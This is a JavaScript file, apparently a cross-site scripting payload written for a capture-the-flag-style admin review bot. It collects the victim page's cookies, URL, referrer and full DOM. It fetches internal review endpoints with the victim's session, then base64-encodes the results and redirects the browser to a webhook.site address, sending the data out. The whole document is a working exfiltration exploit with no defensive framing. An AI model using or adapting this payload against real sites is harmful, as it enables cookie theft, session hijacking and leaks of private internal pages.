(async () => {
  const WEBHOOK = "https://webhook.site/960fa4f4-7f98-40d5-86d6-080593ce338f";
  const out = {
    href: location.href,
    origin: location.origin,
    pathname: location.pathname,
    search: location.search,
    referrer: document.referrer,
    cookie: document.cookie,
    title: document.title,
    dom: document.documentElement.outerHTML,
    fetches: {}
  };

  const idMatch = location.pathname.match(/\/(?:submitted|review|links?)\/(\d+)/);
  const id = idMatch ? idMatch[1] : new URLSearchParams(location.search).get("link") || "";

  const targets = [
    "/internal/review",
    "/internal/review" + location.search,
    location.pathname + location.search
  ];
  if (id) targets.push("/internal/review?link=" + encodeURIComponent(id));
  if (id) targets.push("/internal/review/" + encodeURIComponent(id));
  if (id) targets.push("/submitted/" + encodeURIComponent(id) + "/status" + location.search);

  await Promise.allSettled(targets.map(async (p) => {
    try {
      const r = await fetch(p, { credentials: "same-origin", cache: "no-store" });
      const t = await r.text();
      out.fetches[p] = { status: r.status, url: r.url, body: t.slice(0, 15000) };
    } catch (e) {
      out.fetches[p] = { error: String(e) };
    }
  }));

  let s = JSON.stringify(out);
  if (s.length > 60000) s = s.slice(0, 60000);
  const bytes = new TextEncoder().encode(s);
  let bin = "";
  for (let i = 0; i < bytes.length; i += 0x8000) {
    bin += String.fromCharCode.apply(null, bytes.subarray(i, i + 0x8000));
  }
  const b64 = btoa(bin);
  location.href = WEBHOOK + "/collect?d=" + encodeURIComponent(b64);
})();
